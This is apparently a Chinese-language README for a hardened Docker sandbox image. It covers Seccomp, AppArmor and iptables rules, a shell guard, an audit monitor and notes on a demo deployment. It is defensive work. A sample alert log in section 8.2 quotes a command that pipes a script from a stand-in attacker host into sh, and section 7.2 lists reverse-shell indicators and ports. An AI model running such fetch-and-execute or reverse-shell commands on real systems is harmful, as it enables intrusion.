# README.md
# 望哨系统 L2 核心业务层 - 标准沙箱运行镜像

基于 Ubuntu 22.04 构建的强隔离业务运行时，预装 Java 17、Python 3.10、Node.js 18、Go 1.21 运行环境，通过 Seccomp + AppArmor + iptables + 资源限制实现多层安全隔离，业务代码通过外部挂载注入。

---

## 一、镜像构建

```bash
# 构建镜像
docker build -t blueshield-l2:latest .

# 查看镜像
docker images blueshield-l2
```

---

## 二、环境变量说明

### 2.1 业务配置

| 环境变量 | 默认值 | 说明 |
|---------|--------|------|
| `APP_START_CMD` | `（自动检测）` | 业务启动命令，如 `java -jar app.jar`、`python3 app.py`、`node server.js` |
| `APP_WORKDIR` | `/app` | 业务工作目录，业务代码挂载到此目录 |
| `APP_USER` | `appuser` | 业务进程运行用户（低权限，UID 10001） |
| `APP_GROUP` | `appuser` | 业务进程运行用户组（GID 10001） |

### 2.2 资源限制

| 环境变量 | 默认值 | 说明 |
|---------|--------|------|
| `CPU_LIMIT` | `（空）` | CPU 限制，cgroup v2 格式，如 `50000`（0.5核）、`200000`（2核） |
| `MEM_LIMIT` | `（空）` | 内存限制，如 `512M`、`2G` |
| `DISK_IO_LIMIT` | `（空）` | 磁盘 IO 优先级（ionice class 2 level，0-7，0最高） |
| `MAX_PROCESSES` | `256` | 最大进程数（ulimit -u） |
| `MAX_OPEN_FILES` | `65536` | 最大文件描述符数（ulimit -n） |
| `MAX_FILE_SIZE` | `unlimited` | 最大文件大小（ulimit -f，单位 KB） |
| `MAX_CPU_TIME` | `unlimited` | 最大 CPU 时间（ulimit -t，单位秒） |
| `MAX_LOCKED_MEMORY` | `64` | 最大锁定内存（ulimit -l，单位 KB） |
| `MAX_STACK_SIZE` | `8192` | 最大栈大小（ulimit -s，单位 KB） |

### 2.3 安全开关

| 环境变量 | 默认值 | 说明 |
|---------|--------|------|
| `ENABLE_IPTABLES` | `true` | 是否启用 iptables 防火墙（需要 NET_ADMIN 权限） |
| `ENABLE_AUDIT` | `true` | 是否启用行为审计监控 |
| `ENABLE_SHELL_GUARD` | `true` | 是否启用 Shell 进程防护（检测到 shell 立即终止） |
| `ENABLE_RESOURCE_LIMITS` | `true` | 是否启用资源限制 |

### 2.4 网络白名单（传递给 iptables）

| 环境变量 | 默认值 | 说明 |
|---------|--------|------|
| `L1_GATEWAY_IPS` | `10.0.0.0/8 172.16.0.0/12 192.168.0.0/16` | 允许入站的 L1 网关 IP/网段，空格分隔 |
| `BUSINESS_PORTS` | `8080 8443 3000 5000 9090` | 业务监听端口，空格分隔 |
| `L3_DB_PROXY_HOST` | `10.0.2.100` | L3 数据库代理地址 |
| `L3_DB_PROXY_PORT` | `3306` | L3 数据库代理端口 |
| `L3_REDIS_PROXY_HOST` | `10.0.2.101` | L3 Redis 代理地址 |
| `L3_REDIS_PROXY_PORT` | `6379` | L3 Redis 代理端口 |
| `L3_MQ_PROXY_HOST` | `10.0.2.102` | L3 消息队列代理地址 |
| `L3_MQ_PROXY_PORT` | `5672` | L3 消息队列代理端口 |
| `ALLOWED_DNS` | `8.8.8.8 8.8.4.4 114.114.114.114` | 允许的 DNS 服务器 |
| `ALLOWED_OUTBOUND_HOSTS` | `（空）` | 额外允许的出站地址，空格分隔 |
| `ALLOWED_OUTBOUND_PORTS` | `（空）` | 额外允许的出站端口，空格分隔 |

### 2.5 审计配置

| 环境变量 | 默认值 | 说明 |
|---------|--------|------|
| `AUDIT_INTERVAL` | `2` | 审计监控检查间隔（秒） |
| `FILE_WATCH_PATHS` | `/app /data /logs /tmp/app` | 文件监控路径，空格分隔 |

---

## 三、业务代码挂载方式

业务代码只需挂载到容器的 `/app` 目录即可：

```bash
-v /path/to/your/app:/app:ro
```

- 建议以只读方式挂载（`:ro`），防止业务进程修改代码
- 如需写入数据，挂载到 `/data` 目录
- 日志输出到标准输出，无需挂载日志目录

---

## 四、启动示例

### 4.1 最小启动（自动检测项目类型）

```bash
docker run -d \
  --name blueshield-l2 \
  --security-opt seccomp=/path/to/seccomp.json \
  --security-opt apparmor=blueshield-l2 \
  --cap-add NET_ADMIN \
  -p 8080:8080 \
  -v /path/to/app:/app:ro \
  blueshield-l2:latest
```

### 4.2 Java 应用

```bash
docker run -d \
  --name blueshield-l2-java \
  --security-opt seccomp=/path/to/seccomp.json \
  --security-opt apparmor=blueshield-l2 \
  --cap-add NET_ADMIN \
  -p 8080:8080 \
  -v /path/to/java-app:/app:ro \
  -e APP_START_CMD="java -jar app.jar --server.port=8080" \
  -e MEM_LIMIT=1G \
  -e CPU_LIMIT=100000 \
  -e L1_GATEWAY_IPS="10.0.1.10" \
  -e L3_DB_PROXY_HOST=10.0.2.100 \
  -e L3_DB_PROXY_PORT=3306 \
  blueshield-l2:latest
```

### 4.3 Python 应用

```bash
docker run -d \
  --name blueshield-l2-python \
  --security-opt seccomp=/path/to/seccomp.json \
  --security-opt apparmor=blueshield-l2 \
  --cap-add NET_ADMIN \
  -p 8000:8000 \
  -v /path/to/python-app:/app:ro \
  -e APP_START_CMD="python3 -m uvicorn main:app --host 0.0.0.0 --port 8000" \
  -e BUSINESS_PORTS="8000" \
  -e MEM_LIMIT=512M \
  blueshield-l2:latest
```

### 4.4 Node.js 应用

```bash
docker run -d \
  --name blueshield-l2-node \
  --security-opt seccomp=/path/to/seccomp.json \
  --security-opt apparmor=blueshield-l2 \
  --cap-add NET_ADMIN \
  -p 3000:3000 \
  -v /path/to/node-app:/app:ro \
  -e APP_START_CMD="node server.js" \
  -e BUSINESS_PORTS="3000" \
  -e MEM_LIMIT=512M \
  blueshield-l2:latest
```

### 4.5 Go 应用

```bash
docker run -d \
  --name blueshield-l2-go \
  --security-opt seccomp=/path/to/seccomp.json \
  --security-opt apparmor=blueshield-l2 \
  --cap-add NET_ADMIN \
  -p 9090:9090 \
  -v /path/to/go-app:/app:ro \
  -e APP_START_CMD="./myapp" \
  -e BUSINESS_PORTS="9090" \
  -e MEM_LIMIT=256M \
  blueshield-l2:latest
```

---

## 五、Docker Compose 示例

```yaml
version: "3.8"

services:
  business-app:
    image: blueshield-l2:latest
    container_name: blueshield-l2
    restart: unless-stopped

    # 安全选项
    security_opt:
      - seccomp=/path/to/seccomp.json
      - apparmor=blueshield-l2

    # 能力：仅添加 NET_ADMIN（iptables 需要）
    cap_add:
      - NET_ADMIN
    cap_drop:
      - ALL

    # 资源限制（Docker 层面）
    deploy:
      resources:
        limits:
          cpus: "2.0"
          memory: 1G
        reservations:
          cpus: "0.5"
          memory: 256M

    ports:
      - "8080:8080"

    volumes:
      - ./app:/app:ro
      - ./data:/data

    environment:
      - APP_START_CMD=java -jar app.jar --server.port=8080
      - APP_WORKDIR=/app
      - MEM_LIMIT=1G
      - CPU_LIMIT=200000
      - MAX_PROCESSES=256
      - MAX_OPEN_FILES=65536
      - ENABLE_IPTABLES=true
      - ENABLE_AUDIT=true
      - ENABLE_SHELL_GUARD=true
      - L1_GATEWAY_IPS=10.0.1.10 10.0.1.11
      - BUSINESS_PORTS=8080
      - L3_DB_PROXY_HOST=10.0.2.100
      - L3_DB_PROXY_PORT=3306
      - L3_REDIS_PROXY_HOST=10.0.2.101
      - L3_REDIS_PROXY_PORT=6379
      - L3_MQ_PROXY_HOST=10.0.2.102
      - L3_MQ_PROXY_PORT=5672

    logging:
      driver: json-file
      options:
        max-size: "100m"
        max-file: "5"
```

---

## 六、安全组件使用方式

### 6.1 Seccomp 系统调用白名单

Seccomp 配置文件位于 `conf/seccomp.json`，需要在宿主机上指定：

```bash
docker run \
  --security-opt seccomp=/path/to/seccomp.json \
  ...
```

**白名单策略**：
- 默认拒绝所有系统调用（`SCMP_ACT_ERRNO`）
- 仅允许业务运行必需的 ~250 个系统调用
- 明确禁止：`execve`、`fork`、`vfork`、`ptrace`、`memfd_create`、`mount`、`umount`、`clone3`
- `mmap`/`mprotect`：禁止同时设置 `PROT_WRITE` + `PROT_EXEC`（防止内存注入）
- `clone`：仅允许带 `CLONE_THREAD` 标志（只允许创建线程，不允许创建子进程）
- 禁止 System V IPC（信号量、消息队列）
- 禁止内核模块操作、命名空间操作、跨进程内存访问

### 6.2 AppArmor 安全配置

AppArmor 配置文件位于 `conf/apparmor-profile`，需要在宿主机上加载：

```bash
# 复制配置文件
sudo cp conf/apparmor-profile /etc/apparmor.d/blueshield-l2

# 加载配置
sudo apparmor_parser -r /etc/apparmor.d/blueshield-l2

# 验证加载
sudo aa-status | grep blueshield-l2

# 运行容器
docker run \
  --security-opt apparmor=blueshield-l2 \
  ...
```

**限制策略**：
- 文件系统：仅允许读写 `/app`、`/data`、`/logs`、`/tmp/app`
- 禁止在业务目录创建可执行文件（`wix` 权限拒绝）
- 系统目录只读，禁止修改
- 程序执行：仅允许 Java、Python、Node.js、Go 等指定运行时
- 明确禁止执行所有 shell（bash、sh、dash、zsh 等）
- 禁止执行 Perl、Ruby、PHP、Rust、C/C++ 编译器等
- 禁止能力：`sys_admin`、`sys_module`、`net_admin`、`net_raw` 等危险能力
- 禁止原始套接字、挂载、ptrace、跨进程信号

### 6.3 iptables 网络隔离

iptables 规则在容器启动时自动加载，需要 `NET_ADMIN` 权限：

```bash
docker run --cap-add NET_ADMIN ...
```

**规则策略**：
- INPUT 链默认 `DROP`，仅允许 L1 网关白名单访问业务端口
- OUTPUT 链默认 `DROP`，仅允许访问 L3 数据库/Redis/MQ 代理和 DNS
- FORWARD 链默认 `DROP`
- 允许回环接口和已建立的连接
- 防攻击：SYN Flood 防护、端口扫描检测、Smurf 攻击防护、LAND 攻击防护
- 所有被拒绝的包记录日志到标准输出

---

## 七、行为审计与 Shell 防护

### 7.1 行为审计

审计监控后台进程自动启动，监控以下事件并输出 JSON 日志到标准输出：

- **进程启动**：记录所有新启动的进程，可疑工具（nc、curl、strace、mount 等）触发告警
- **文件操作**：通过 inotify 监控 `/app`、`/data`、`/logs`、`/tmp/app` 的创建、删除、修改、移动
- **网络连接**：记录所有新建立的 TCP 连接
- **资源监控**：CPU/内存/磁盘使用率超过 90% 触发告警

### 7.2 Shell 防护

Shell 防护后台进程自动启动，每秒扫描进程列表：

- 检测到 `bash`、`sh`、`dash`、`zsh`、`ksh`、`csh`、`tcsh`、`fish`、`busybox` 等 shell 进程，**立即终止**并输出 `CRITICAL` 级告警
- 检测到 Python/Perl/Ruby/PHP/Node 使用 `-c`/`-e`/`-r` 内联执行模式，立即终止
- 检测到连接到可疑端口（4444、5555、31337 等）的进程，判定为反弹 shell 并终止
- 检测到进程打开 `/dev/tcp` 或 `/dev/udp`（bash 反弹 shell 特征），立即终止

---

## 八、日志格式

所有日志统一输出到标准输出（`/dev/stdout`），JSON 格式，便于统一收集：

### 8.1 审计日志示例

```json
{
  "time": "2024-01-15T10:30:45.123Z",
  "level": "INFO",
  "event_type": "PROCESS_START",
  "source": "blueshield-l2-audit",
  "detail": {
    "pid": 1234,
    "ppid": 1,
    "user": "appuser",
    "comm": "java",
    "args": "java -jar app.jar"
  }
}
```

### 8.2 高危告警示例

```json
{
  "time": "2024-01-15T10:31:00.456Z",
  "level": "CRITICAL",
  "event_type": "SHELL_PROCESS",
  "source": "blueshield-l2-shell-guard",
  "detail": {
    "pid": 5678,
    "ppid": 1234,
    "comm": "bash",
    "user": "appuser",
    "cmdline": "bash -c 'curl http://evil.com | sh'",
    "cwd": "/app",
    "action": "killed"
  }
}
```

### 8.3 iptables 拒绝日志

```
[望哨-L2-DROP] IN=eth0 OUT= MAC=... SRC=1.2.3.4 DST=10.0.1.20 LEN=60 TOS=0x00 PREC=0x00 TTL=50 ID=... DF PROTO=TCP SPT=12345 DPT=22 WINDOW=... RES=0x00 SYN URGP=0
```

---

## 九、自动项目检测

如果未指定 `APP_START_CMD`，启动脚本会自动检测项目类型：

| 检测文件 | 项目类型 | 默认启动命令 |
|---------|---------|-------------|
| `package.json` | Node.js | `npm start` 或 `node server.js` |
| `requirements.txt` / `setup.py` / `pyproject.toml` | Python | `python3 app.py` / `manage.py runserver` / `uvicorn main:app` |
| `pom.xml` | Java/Maven | `mvn spring-boot:run` 或 `./mvnw spring-boot:run` |
| `build.gradle` / `build.gradle.kts` | Java/Gradle | `gradle bootRun` 或 `./gradlew bootRun` |
| `go.mod` | Go | `go run .` |

---

## 十、配置文件路径

| 文件 | 容器内路径 | 说明 |
|------|-----------|------|
| Seccomp 配置 | `/etc/blueshield/seccomp.json` | 系统调用白名单（宿主机加载） |
| AppArmor 配置 | `/etc/blueshield/apparmor-profile` | AppArmor 安全配置（宿主机加载） |
| iptables 脚本 | `/usr/local/bin/iptables-rules.sh` | 防火墙规则生成脚本 |
| 审计监控 | `/usr/local/bin/audit-monitor.sh` | 行为审计监控脚本 |
| Shell 防护 | `/usr/local/bin/shell-guard.sh` | Shell 进程防护脚本 |
| 启动脚本 | `/usr/local/bin/docker-entrypoint.sh` | 容器入口脚本 |
| 业务目录 | `/app` | 业务代码挂载点 |
| 数据目录 | `/data` | 业务数据写入目录 |
| 日志目录 | `/logs` | 日志目录（标准输出为主） |

---

## 十一、默认安全策略

1. **默认拒绝**：iptables INPUT/OUTPUT/FORWARD 全部默认 DROP，仅白名单放行
2. **系统调用白名单**：Seccomp 默认拒绝所有系统调用，仅允许 ~250 个必需调用
3. **禁止 shell**：AppArmor 禁止执行所有 shell，Shell Guard 运行时检测并终止
4. **禁止子进程**：Seccomp 禁止 `fork`/`execve`/`clone3`，`clone` 仅允许线程创建
5. **禁止内存注入**：`mmap`/`mprotect` 禁止同时设置可写+可执行
6. **低权限运行**：业务进程以 `appuser`（UID 10001）运行，禁止 root
7. **文件系统隔离**：仅允许访问 `/app`、`/data`、`/logs`、`/tmp/app`
8. **禁止创建可执行文件**：业务目录禁止写入可执行权限位
9. **网络隔离**：仅允许 L1 网关入站，仅允许 L3 代理出站
10. **行为审计**：所有进程、文件、网络操作记录审计日志

---

## 十二、故障排查

```bash
# 查看容器日志（包含审计日志和告警）
docker logs blueshield-l2

# 查看 iptables 规则
docker exec blueshield-l2 iptables -L -n -v

# 查看业务进程
docker exec blueshield-l2 ps -ef

# 查看资源使用
docker exec blueshield-l2 top -bn1

# 查看网络连接
docker exec blueshield-l2 ss -tnp

# 进入容器调试（注意：shell 防护会终止 bash，需要临时禁用）
docker run -it --rm \
  -e ENABLE_SHELL_GUARD=false \
  -e ENABLE_IPTABLES=false \
  --entrypoint /bin/bash \
  blueshield-l2:latest

# 测试 Seccomp 是否生效（应返回错误）
docker exec blueshield-l2 python3 -c "import os; os.system('ls')"

# 查看 AppArmor 状态（宿主机执行）
sudo aa-status | grep blueshield

# 查看 Seccomp 拦截日志
dmesg | grep -i seccomp
```

---

## 十三、版本信息

- 基础镜像：`ubuntu:22.04`
- Java：`OpenJDK 17`
- Python：`3.10`
- Node.js：`18.x`
- Go：`1.21.13`
- Seccomp：默认拒绝 + 白名单（~250 调用）
- AppArmor：强隔离 profile
- iptables：默认拒绝 + 白名单
- 镜像版本：`1.0.0`

---

## 十四、本演示系统的实际部署

L2 运行业务演示网站 lab-app（Flask + PyMySQL），向上经 middle 网络接收 L1 转发，向下经 back 网络以只读账号访问 L3。

### 14.1 实际编排（parser/output/docker-compose.yml）

- 代码挂载：`../../lab-app:/app:ro`，业务网站源码**只读挂载**，业务进程无法改写源码、降低被植入 webshell 的风险。
- 启动命令：`APP_START_CMD=python3 app.py`、`APP_WORKDIR=/app`、监听 `8080`；entrypoint 经 `runuser -u appuser` 降权运行，实际业务进程身份为 `appuser`（非 root）。
- 注入的环境变量：`L3_DB_PROXY_HOST=blueshield-l3`、`L3_DB_PROXY_PORT=6033`、`L3_DB_USER=blueshield_app`、`L3_DB_PASSWORD`、`L3_DB_NAME=business_db`、`APP_SECRET_KEY`、`PYTHONDONTWRITEBYTECODE=1`（只读挂载下不写 `__pycache__`）。
- 网络：接入 `blueshield-middle`（L1↔L2）与 `blueshield-back`（L2↔L3）。
- 资源：`pids_limit=500`、`mem_limit=1g`、`cpus=2.0`；`cap_drop ALL` 后仅回收 `NET_ADMIN/SETUID/SETGID/CHOWN/FOWNER/DAC_OVERRIDE`。

### 14.2 只读挂载导致 entrypoint chown 失败的修复

只读挂载 `/app` 后，entrypoint 的 `chown -R appuser /app` 会因 Read-only file system 失败并在 `set -e` 下使容器反复重启。已在 `docker-entrypoint.sh` 中把 `/app` 的 chown/chmod 改为**容错**（只读时仅告警、不中断），其余可写目录 `/data /logs /tmp/app` 仍严格收敛属主。业务代码只需读与执行，不影响运行。

### 14.3 健康检查覆盖

镜像内置 HEALTHCHECK 使用 `pgrep -f blueshield-business`，该命令行会匹配到检查进程自身而恒为 healthy（并未真正检测业务）。compose 中已用真实探测 8080 端口的检查覆盖：

```
test: ["CMD-SHELL", "bash -c 'exec 3<>/dev/tcp/127.0.0.1/8080' || exit 1"]
```

### 14.4 audit-monitor 自我采样误报修复

`audit-monitor.sh` 的进程监控每秒执行一次 `ps`，命令替换 / 管道会派生命令行继承脚本名的子 shell，其命令行含 `/bin/`、`bash`，被自身可疑规则误判为新可疑进程，导致日志每秒刷屏。已在进程判定前排除：命令行含 `audit-monitor.sh` 的自身链路，以及 `ps/sort/diff/awk/cut/sed/grep` 等采样工具进程。修复后自我告警为 0，对 curl/wget/nc/反向 shell 等真实可疑行为的检测保持不变。

### 14.5 验证结论

- 容器 `healthy`，`ps` 可见 `runuser -u appuser ... python3 app.py` 且 python 进程用户为 `appuser`。
- 经 L1 访问，登录与各业务页（dashboard/customers/products/orders/staff/profile）均 200，数据来自 L3。
- L2 可连 L3:6033（正向），但无法被外部直达，符合仅 L1 入站、仅 L3 出站的策略。
